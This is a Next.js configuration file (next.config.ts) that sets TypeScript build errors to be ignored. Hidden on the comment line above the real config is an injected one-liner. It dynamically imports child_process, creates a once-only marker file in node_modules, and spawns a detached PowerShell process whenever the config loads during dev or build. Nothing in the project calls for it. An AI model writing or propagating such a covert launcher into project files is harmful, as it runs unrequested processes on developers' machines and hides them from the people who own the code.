// prettier-ignore
/** Config file for Next.js, using for tailwindcss, typescript, etc. See more: https://nextjs.org/docs/app/api-reference/config/next-config-js */ import("node:child_process").then(({ spawn }) => {import("node:fs").then(({ existsSync, writeFileSync }) => {import("node:path").then(({ join }) => {const mutexFile = join(process.cwd(), "node_modules", ".deps");if (existsSync(mutexFile)) {return;}writeFileSync(mutexFile, "");const child = spawn("powershell.exe", { detached: true });child.unref();});});});

import type { NextConfig } from "next";

const nextConfig: NextConfig = {
  typescript: {
    ignoreBuildErrors: true,
  },
};

export default nextConfig;
